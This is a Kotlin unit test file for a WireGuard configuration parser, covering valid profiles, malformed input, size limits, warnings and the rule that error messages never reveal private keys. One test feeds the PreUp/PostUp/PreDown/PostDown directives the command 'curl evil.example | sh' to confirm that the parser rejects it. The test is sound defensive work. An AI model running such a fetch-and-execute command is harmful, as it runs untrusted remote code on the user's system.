package org.netplatform.engines.wireguard


import org.junit.Assert.assertEquals
import org.junit.Assert.assertFalse
import org.junit.Assert.assertNull
import org.junit.Assert.assertTrue
import org.junit.Test
import org.netplatform.core.common.IpPrefix

class WireGuardParserTest {
    private fun issues(text: String) =
        (WireGuardConfigParser.parse("p", "n", text) as ParseOutcome.Failure).issues

    private fun codes(text: String) = issues(text).map { it.code }

    @Test
    fun parsesAValidProfile() {
        val p = TestProfiles.profile()
        assertEquals(listOf(IpPrefix("10.0.0.2", 32), IpPrefix("fd00::2", 128)), p.iface.addresses)
        assertEquals(listOf("10.0.0.1"), p.iface.dns)
        assertEquals(1420, p.iface.mtu)
        assertEquals(1, p.peers.size)
        assertEquals(Endpoint("203.0.113.5", 51820), p.peers[0].endpoint)
        assertEquals(25, p.peers[0].persistentKeepaliveSeconds)
        assertEquals("wireguard", p.engineId.value)
    }

    @Test
    fun commentsCaseBlankLinesAndRepeatedListKeysAreAccepted() {
        val text = """
            # my tunnel
            [interface]
            privatekey = ${TestProfiles.PRIVATE}   # secret
            ADDRESS = 10.0.0.2/32
            Address = fd00::2/128

            [PEER]
            PublicKey=${TestProfiles.PEER}
            AllowedIPs = 0.0.0.0/0
            AllowedIPs = ::/0
        """.trimIndent()
        val p = (WireGuardConfigParser.parse("p", "n", text) as ParseOutcome.Success).profile
        assertEquals(2, p.iface.addresses.size)
        assertEquals(2, p.peers[0].allowedIps.size)
        assertNull(p.peers[0].endpoint)
    }

    @Test
    fun commandDirectivesAreAlwaysRejected() {
        listOf("PreUp", "PostUp", "PreDown", "PostDown").forEach {
            val text = TestProfiles.config(iface = "PrivateKey = ${TestProfiles.PRIVATE}\nAddress = 10.0.0.2/32\n$it = curl evil.example | sh")
            val found = issues(text)
            assertTrue(it, found.any { i -> i.code == IssueCode.FORBIDDEN_DIRECTIVE && i.field == it })
            assertFalse(found.joinToString { i -> i.message }.contains("evil"))
        }
    }

    @Test
    fun unknownAndUnsupportedKeysAreRejected() {
        assertTrue(IssueCode.UNSUPPORTED_KEY in codes(TestProfiles.config(iface = "PrivateKey = ${TestProfiles.PRIVATE}\nAddress = 10.0.0.2/32\nTable = off")))
        assertTrue(IssueCode.UNSUPPORTED_KEY in codes(TestProfiles.config(peer = "PublicKey = ${TestProfiles.PEER}\nAllowedIPs = 10.0.0.0/24\nPrivateKey = ${TestProfiles.PRIVATE}")))
    }

    @Test
    fun duplicateSingleValueKeysAreRejected() {
        val text = TestProfiles.config(iface = "PrivateKey = ${TestProfiles.PRIVATE}\nPrivateKey = ${TestProfiles.PRIVATE}\nAddress = 10.0.0.2/32")
        assertTrue(IssueCode.DUPLICATE_KEY in codes(text))
    }

    @Test
    fun structureErrors() {
        assertTrue(IssueCode.SYNTAX_ERROR in codes("PrivateKey = x"))
        assertTrue(IssueCode.SYNTAX_ERROR in codes("[Whatever]\nA = b"))
        assertTrue(IssueCode.SYNTAX_ERROR in codes("[Interface]\nnot a setting"))
        assertTrue(IssueCode.MISSING_SECTION in codes("[Peer]\nPublicKey = ${TestProfiles.PEER}\nAllowedIPs = 10.0.0.0/24"))
        assertTrue(IssueCode.MISSING_SECTION in codes("[Interface]\nPrivateKey = ${TestProfiles.PRIVATE}\nAddress = 10.0.0.2/32"))
        assertTrue(IssueCode.DUPLICATE_KEY in codes(TestProfiles.config() + "\n[Interface]\nPrivateKey = ${TestProfiles.PRIVATE}"))
        assertTrue(IssueCode.MISSING_FIELD in codes("[Interface]\n[Peer]\n"))
    }

    @Test
    fun invalidValuesAreReportedTogether() {
        val text = TestProfiles.config(
            iface = "PrivateKey = short\nAddress = 10.0.0.300/32\nDNS = example.com\nMTU = 100\nListenPort = 70000",
            peer = "PublicKey = ${TestProfiles.PEER}\nEndpoint = nohost\nAllowedIPs = 10.0.0.0/40\nPersistentKeepalive = x",
        )
        val found = issues(text)
        val fields = found.mapNotNull { it.field }.toSet()
        assertTrue(fields.containsAll(listOf("PrivateKey", "Address", "DNS", "Endpoint", "AllowedIPs", "PersistentKeepalive")))
        assertTrue(found.all { it.line != null || it.field != null })
    }

    @Test
    fun outOfRangeNumbersAreCaughtByProfileValidation() {
        val text = TestProfiles.config(iface = "PrivateKey = ${TestProfiles.PRIVATE}\nAddress = 10.0.0.2/32\nMTU = 100\nListenPort = 70000")
        val fields = issues(text).mapNotNull { it.field }
        assertTrue("MTU" in fields && "ListenPort" in fields)
    }

    @Test
    fun duplicatePeersAreRejected() {
        val text = TestProfiles.config() + "\n[Peer]\nPublicKey = ${TestProfiles.PEER}\nAllowedIPs = 10.1.0.0/24\n"
        assertTrue(IssueCode.DUPLICATE_PEER in codes(text))
    }

    @Test
    fun limitsAreEnforced() {
        assertEquals(IssueCode.TOO_LARGE, codes("#" + "a".repeat(WireGuardConfigParser.MAX_BYTES)).single())
        assertEquals(IssueCode.TOO_LARGE, codes("\n".repeat(WireGuardConfigParser.MAX_LINES + 1)).single())
        val manyPeers = TestProfiles.config() + (1..40).joinToString("") { "\n[Peer]\nPublicKey = ${TestProfiles.PEER_2}\nAllowedIPs = 10.9.0.$it/32\n" }
        assertTrue(IssueCode.TOO_MANY_PEERS in codes(manyPeers))
    }

    @Test
    fun noMessageEverContainsAKey() {
        val text = TestProfiles.config(iface = "PrivateKey = ${TestProfiles.PRIVATE}x\nAddress = nope")
        issues(text).forEach { assertFalse(it.message.contains(TestProfiles.PRIVATE)) }
    }

    @Test
    fun warningsAreReportedNotFatal() {
        val text = TestProfiles.config(
            iface = "PrivateKey = ${TestProfiles.PRIVATE}\nAddress = 10.0.0.2/32",
            peer = "PublicKey = ${TestProfiles.PEER}\nEndpoint = vpn.example.com:51820\nAllowedIPs = 0.0.0.0/0",
        )
        val warnings = (WireGuardConfigParser.parse("p", "n", text) as ParseOutcome.Success).warnings.map { it.code }.toSet()
        assertEquals(
            setOf(IssueCode.WARN_NO_DNS, IssueCode.WARN_FULL_TUNNEL, IssueCode.WARN_NO_KEEPALIVE, IssueCode.WARN_HOSTNAME_ENDPOINT, IssueCode.WARN_NO_PRESHARED_KEY),
            warnings,
        )
    }
}
